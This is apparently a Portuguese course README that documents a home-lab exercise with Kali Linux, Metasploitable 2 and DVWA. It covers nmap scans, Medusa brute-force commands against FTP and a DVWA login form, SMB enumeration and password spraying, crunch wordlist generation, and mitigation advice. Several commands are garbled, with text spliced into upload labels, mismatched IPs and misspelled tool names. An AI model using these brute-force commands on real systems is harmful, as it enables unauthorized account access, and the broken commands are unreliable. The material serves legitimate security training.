# DIO cybersecurity : Descrição do Desafio

Implementar, documentar e compartilhar um projeto prático utilizando Kali Linux e a ferramenta Medusa, em conjunto com ambientes vulneráveis (por exemplo, Metasploitable 2 e DVWA), para simular cenários de ataque de força bruta e exercitar medidas de prevenção.

Configurar o ambiente: duas VMs (Kali Linux e Metasploitable 2) no VirtualBox, com rede interna (host-only).
Executar ataques simulados: força bruta em FTP, automação de tentativas em formulário web (DVWA) e password spraying em SMB com enumeração de usuários.
Documentar os testes: wordlists simples, comandos utilizados, validação de acessos e recomendações de mitigação.


# DIO  Módulo 4 — Segurança de login no Kali Linux

## Antes de começar

1. No VirtualBox, ligue o **Kali Linux** e o **Metasploitable 2**. Conecte as duas máquinas virtuais à mesma rede **Somente hospedeiro (Host-only)**. Mantenha o Metasploitable 2 apenas nessa rede.
2. Na tela do **Metasploitable 2**, abra o terminal e digite `ip addr`. Procure o endereço IPv4 da interface de rede. 
3. Abra o terminal do **Kali Linux**. Os exemplos usam `192.168.56.102`. Troque esse endereço pelo IP que você encontrou. Se o DVWA estiver em outra VM, abra o endereço dessa VM no navegador.

## 1. Testar a conexão

ping -c 3 192.168.56.102

O Kali envia três solicitações. Se aparecer `3 received`, recebeu três respostas. Se aparecer `0 received`, confira o IP e se as duas VMs estão ligadas e na mesma rede.


## 2. Portas e serviços de rede

Nesta etapa do projeto do Módulo 4 da DIO, analisei cinco portas TCP no contexto do laboratório com Kali Linux e Metasploitable 2. O objetivo foi entender para que serve cada porta e quais cuidados de segurança se aplicam aos serviços associados.

**Porta TCP	Serviço associado	Função**

21 --FTP	-- Recebe comandos para transferência de arquivos. O FTP tradicional transmite credenciais e dados sem criptografia.

22 -- 	SSH	 -- Permite acesso remoto ao terminal por uma conexão criptografada. Também pode ser usado para transferir arquivos via SFTP.

80 --	HTTP --	Disponibiliza páginas e aplicações web. O HTTP simples transmite dados sem criptografia.

139 --	NetBIOS Session Service --	Permite o compartilhamento de arquivos e impressoras via SMB sobre NetBIOS, comum em ambientes legados.

445 --	SMB direto sobre TCP --	Permite o compartilhamento de arquivos e impressoras em redes Windows e em servidores Linux com Samba.


**Ver quais serviços estão disponíveis**

nmap -sV -p 21,22,80,139,445 192.168.56.102

Procure `open` na saída. Isso indica que há um serviço aceitando conexões naquela porta. A coluna `SERVICE` identifica o serviço, quando possível. Neste laboratório, as portas de interesse são 21 (FTP), 22 (SSH), 80 (web) e 139 ou 445 (SMB).


## 3. Testar o login FTP

ftp 192.168.56.102

Quando o programa pedir, digite o usuário e a senha da conta de teste fornecida no laboratório. Compare uma tentativa com senha errada e outra com a senha correta.

| Resposta | O que significa |
|---|---|
| `220` | O servidor respondeu e está pronto para receber o login. |
| `530` | O login foi recusado neste teste. |
| `230` | O login foi aceito. |

**Digite `quit` para fechar a sessão.**

Código 1: Kali Linux  Conectividade e verificação de serviços

Passo 1:  [Uploadping -c 3 192.168.56.102ing 1 Kali Linux  Teste de conectividade.txt…]()

Passo 2: [Uploading 2 Kali Linux  Identinmap -sV -p 21,22,80,445,139 192.168.56.192ficação de serviços com Nmap.txt…]()

Passo 3: [Uploading 3 Kali Linux  Coftp 192.168.56.192nexão ao serviço FTP.txt…]()


**Código 2 :  Kali Linux  Conectividade e descobrir senha de acesso**

Passo 1: [Uecho -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txtploading 1 Kali Linux  Criação das listas.txt…]()

Passo 2: [medusa -h 192.168.56.192 -u user.txt -p  pass.txt -m ftp -t 6Uploading 2 Kali Linux Medusa e autenticação FTP.txt…]()

Passo 3: [Upftp 192.168.56.192loading 3 Kali Linux  Conexão ao serviço FTP.txt…]()


## 4. Testar o login web no DVWA

1. No navegador do Kali, abra a página do DVWA indicada no seu laboratório.
2. Faça um login com a conta de teste e uma senha errada. Anote a mensagem e o horário.
3. Repita com a senha correta. Verifique se você entrou na área autenticada e compare com o resultado anterior.

Se houver logs de autenticação, confira os dois horários. O código HTTP `200` pode aparecer mesmo quando o login é recusado.

**Código:  Kali Linux  Ataque de força bruta em formulários de login web**

Passo 1: [Uploaecho -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
echo -e "user\nmsfadmin\nadmin\nroot" > users.txtding 1 Kali Linux  Criação das listas.txt…]()

Passo 2: [Uploading medusa -h 192.168.56.192 -u user.txt -p  pass.txt -m http\
-m PAGE:'/dwva/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=login' \
-m 'FAIL=Login failed' -t 62 Kali Linux Medusa descobri senha fromulario weg.txt…]()


## 5. Conferir os compartilhamentos SMB

Troque `USUARIO_DE_TESTE` pelo nome da conta autorizada do laboratório.

smbclient -L //192.168.56.102 -U USUARIO_DE_TESTE

Digite a senha quando solicitada. Anote os nomes dos compartilhamentos listados e compare com os que a conta deveria visualizar.

**Código: Kali Linux  Ataque Enumeração SMB e Password Spraying**

Passo 1: [Uploading enum4linux -a 192.168.56.102 | tee enum4_output.txt 1 Kali Linux  Conexão ao serviço.txt…]()

Passo 2: [Uploadin  less enum4_output_auth.txtg 2 Kali Linux  Abri o serviço.txt…]()

Passo 3: [Upecho -e "user\nmsfadmin\nservice" > smb_users.txt
loading 3 Kali Linux  Criação das listas SMB.txt…]()

Passo 4: [4 Kali Linux  Criação das senhas SMB.txt](https://github.com/user-attachments/files/35562174/4.Kali.Linux.Criacao.das.senhas.SMB.txt)
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt

Passo 5: medusa -h 192.168.56.102 -U smb_user.txt -P  senhas_spray.txt -M smbnt -t 2 -T 50
[5  Kali Linux Medusa.txt](https://github.com/user-attachments/files/35562177/5.Kali.Linux.Medusa.txt)

Passo 6: smbclient -L //192.168.56.102 -U msfadmin
[6  Kali Linux Comando SMBClient.txt](https://github.com/user-attachments/files/35562178/6.Kali.Linux.Comando.SMBClient.txt)


## Testar força bruta com Medusa

O **Medusa** é apresentado no treinamento para ilustrar tentativas automatizadas de autenticação. Na **força bruta**, várias senhas são tentadas. No **password spraying**, uma ou poucas senhas são tentadas em várias contas.

| Serviço | Como reduzir o risco |
|---|---|
| FTP | Desativar o FTP legado quando possível e usar SFTP para transferências. |
| Web | Limitar a frequência de tentativas e monitorar falhas repetidas. |
| SMB | Restringir o acesso à rede necessária e revisar permissões de compartilhamento. |

**Código: Medusa**

1- medusa -h 192.168.56.192 -u user.txt -p  pass.txt -m ftp -t 6

2- medusa -h 192.168.56.192 -u user.txt -p  pass.txt -m http\
-m PAGE:'/dwva/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=login' \
-m 'FAIL=Login failed' -t 6

3- medusa -h 192.168.56.102 -U smb_user.txt -P  senhas_spray.txt -M smbnt -t 2 -T 50

## Recomendações de mitigação

- Fortalecer a autenticação. Ativar a autenticação multifator (MFA) onde houver suporte, substituir credenciais padrão e usar senhas longas e exclusivas para cada serviço. Isso reduz o risco de acesso por adivinhação ou reutilização de senhas vazadas. 
  
- Limitar tentativas de login. Aplicar atrasos progressivos ou bloqueios temporários após falhas repetidas na mesma conta. Monitorar também falhas em várias contas a partir de uma mesma origem, um possível sinal de password spraying. 
  
- Monitorar os registros de autenticação. Registrar horário, conta, origem e resultado do login, sem gravar senhas. Gerar alertas para falhas repetidas e para um login bem-sucedido após várias falhas, tratando esses eventos como sinais para investigação.
  
- Reduzir a exposição dos serviços. Desativar serviços sem uso, restringir o SSH (22/TCP) a origens autorizadas e limitar o compartilhamento de arquivos (139 e 445/TCP) às redes que precisam dele. Evitar expor SMB à internet. 
  
- Criptografar o tráfego. Usar SFTP para transferência de arquivos no lugar do FTP tradicional (21/TCP) e HTTPS (443/TCP) para páginas de login e aplicações que tratam dados sensíveis. 
  

**Uso de senhas fortes**

Use senha de  10 a 14 caracteres, prefira 14. Use um gerenciador de senhas para gerar uma combinação aleatória de letras maiúsculas, minúsculas, números e símbolos. Crie uma senha diferente para cada conta e ative a autenticação multifator (MFA) sempre que disponível.

**Como criar uma senha a partir de uma frase** 

1. Escolha uma frase pessoal que seja fácil de lembrar e difícil de adivinhar. Neste exemplo, a frase é **“Viveu sete anos que mais dois jogadores livres do exa de novembro”**.
2. Pegue a primeira letra de cada palavra e transforme sete em 7 e dois em 2. O resultado é **v7aqm2jldedn**.
3. Alterne algumas letras entre maiúsculas e minúsculas e insira símbolos. Um resultado possível é V7a!Qm2jLdE#dN, com 14 caracteres.
   
**Quatro exemplos de formato** 

| Comprimento	        |        Exemplo |
|---|---|
| '10 caracteres'	      |        v7!Qm2#Lx9 |
| '12 caracteres'	      |        R8@kN4!zT2%q |
| '13 caracteres'      |        p6$Wj3&Yf8!Qa |
| '14 caracteres'	      |        V7a!Qm2jLdE#dN |


**Comentário sobre os testes:**

Senhas longas, aleatórias e exclusivas, com letras maiúsculas, minúsculas, números e símbolos, são mais difíceis de adivinhar. Esse perfil reduz a chance de acerto em tentativas por força bruta ou por dicionário e reforça a segurança da autenticação.

## Recursos Úteis

- [Material do desafio DIO](https://hermes.dio.me/files/assets/2dd3d3ad-b7e5-4325-8d1d-ddd8e7205fea.pdf)
- [Manual do Nmap](https://nmap.org/book/)
- [OWASP — Autenticação](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)
- [MITRE ATT&CK — Password Spraying](https://attack.mitre.org/techniques/T1110/003/)

**GitHub**
- https://github.com/cassiano-dio - GitHub do Instrutor

**ISOs**
- https://archive.org/download/Windows7_x86-x64_ptBR_Pack_MSDN/ - Windows 7
- https://archive.org/download/WinXPProSP3PortugueseBrazilian/  - Windows XP
- https://www.microsoft.com/pt-br/software-download/windows10ISO - Windows 10
- https://www.kali.org/get-kali/#kali-platforms - Kali Linux

**Arquivo com N.txt para teste de quebra de senha**

[Password txt.zip](https://github.com/user-attachments/files/35563255/Password.txt.zip)

[Kali Linux - Criar WordList.txt](https://github.com/user-attachments/files/35589568/Kali.Linux.-.Criar.WordList.txt)

Ferramenta: crunch

===================================================================

Criando Wordlists com Crunch no Kali Linux
Link do video: https://www.youtube.com/watch?v=f5KQTQnRqMs

===================================================================
1 - criar
mkdir wordlists

2 - salvar
cd wordlists

3 - Coamndo de criação
crunch -h

4- 
crunch NumMin NumMax -o SaidaDoArquivo

5- Documentação do crunch
main crunch

6- Voltar paar pasta vazia
ls

7- cod wordlist de pin de 4 digitos
Curnch 4 4 0123456789 -o pincode.txt

8- visualizar arquivos gerador no pincode.txt
cat pincode.txt

9- visualizar as primeira 10 linhas do pincode.txt
heard pincode.txt

10- visualizar as ultimas 10 linhas do pincode.txt
tall pincode.txt

11-cod wordlist de letras alfabética minusculas
Curnch 5 5 abcdefghijklmnopqrtuvxzwyz -o senhas_minusculas.txt

12-visualizar as primeira 20 linhas do senhas_minusculas.txt
heard -n 20 senhas_minusculas.txt

13- cod wordlist alfanumericas minusculas
Curnch 6 6 abcdefghijklmnopqrtuvxzwyz0123456789 -o senhas_alfanumeric.txt

14-cod wordlist alfanumericas manusculas
Curnch 6 6 ABCDEFGHIJKLMNOPQRTUVXZWYZ0123456789  -o senhas_alfanumeric.txt

15- Senha alatorios com comprimentos de 4 a 5 caractéries
Curnch 4 5 -o senhas_alatorios.txt

16- cod wordlist com simbolos
Nota:

@  será substiruido por letras minusculas

,  será substiruido por letras mainusculas

%  será substiruido por numeros

^  será substiruido por caracteres especiais


Curnch 6 6 -t Rei%%%  SubNum.txt


17- Senha com numeros de celular do estado de são paulo
Curnch 11 11 0123456789 -o celulares.txt -t 119%%%%%%%%


18-Senha baseada em placa de automóveis
Curnch 7 7 0123456789 -o placas.txt -t ,,,%%%%


19- Visualizar quandtidade de linhas gerada(Senha baseada em placa de automóveis)
wc -l placas.txt

20-cod wordlist com simbolos e caracter especial
Curnch 6 6 -t Rei%%^  SubNumC.txt

21- Senha salada mista 

Curnch 7 7 -o misto.txt -t @,Rei^%

22- Senha com palavra chave, ano de nascimento, carcter especial.
Curnch 8 8 -o misto2.txt -t Rei19%%^

23- Senha wordlis com palavras do texto misturadas
Curnch 0 0 -o misto.txt -p O Rei dos Hackers

24- Criando senha com charset.lst
nano /usr/share/crunch/charset.lst

25-  charset.lst --- symbols14
Curnch 4 5 -f /usr/share/crunch/charset.lst symbols14 -o simbol.txt

26- charset.lst --- mixalpha-sv
Curnch 2 3 -f /usr/share/crunch/charset.lst mixalpha-sv -o simbolsv.txt

27-

28-

29-

30-









## Documentações Oficiais

Kali Linux – Site Oficial

DVWA – Damn Vulnerable Web Application

Medusa – Documentação

Nmap – Manual Oficial

## Materiais Complementares sobre GitHub

GitHub Quick Start – Repositório com links para aulas de Git e GitHub

GitBook: Formação GitHub Certification – Material textual sobre GitHub

Documentação do GitHub – Guia completo para uso do GitHub

GitHub Markdown – Guia de sintaxe de Markdown
